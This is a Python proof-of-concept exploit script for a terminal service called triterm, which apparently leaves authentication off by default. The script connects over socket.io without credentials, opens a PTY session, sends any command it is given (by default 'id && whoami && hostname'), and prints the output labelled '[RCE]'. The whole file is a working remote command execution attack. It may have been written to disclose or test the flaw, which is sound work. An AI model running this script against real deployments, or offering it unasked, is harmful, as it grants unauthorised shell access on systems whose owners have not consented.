#!/usr/bin/env python3
"""
triterm — Unauthenticated PTY Shell (REQUIRE_AUTH=false default)
Usage: python3 unauth_shell.py <ws_url> [command]
Example: python3 unauth_shell.py ws://localhost:3000 "id && whoami"
"""
import asyncio, json, sys
import socketio

sio = socketio.AsyncClient()
terminal_id = None
command = "id && whoami && hostname"

@sio.event
async def connect():
    print("[+] Connected (no credentials used)")
    await sio.emit("create-terminal", {"cols": 80, "rows": 24}, callback=on_terminal)

async def on_terminal(resp):
    global terminal_id
    if "error" in resp:
        print(f"[-] Error: {resp['error']}")
        await sio.disconnect()
        return
    terminal_id = resp["terminalId"]
    print(f"[+] Terminal created: {terminal_id}")
    await sio.emit("terminal-input", {"terminalId": terminal_id, "data": command + "\n"})
    print(f"[+] Sent: {command!r}")

@sio.on("terminal-output")
async def on_output(data):
    if data.get("terminalId") == terminal_id:
        output = data.get("data", "").strip()
        if output:
            print("[RCE]", output)

async def main(url: str, cmd: str):
    global command
    command = cmd
    await sio.connect(url)
    await asyncio.sleep(3)
    await sio.disconnect()

if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3000"
    cmd = sys.argv[2] if len(sys.argv) > 2 else "id && whoami && hostname"
    asyncio.run(main(url, cmd))
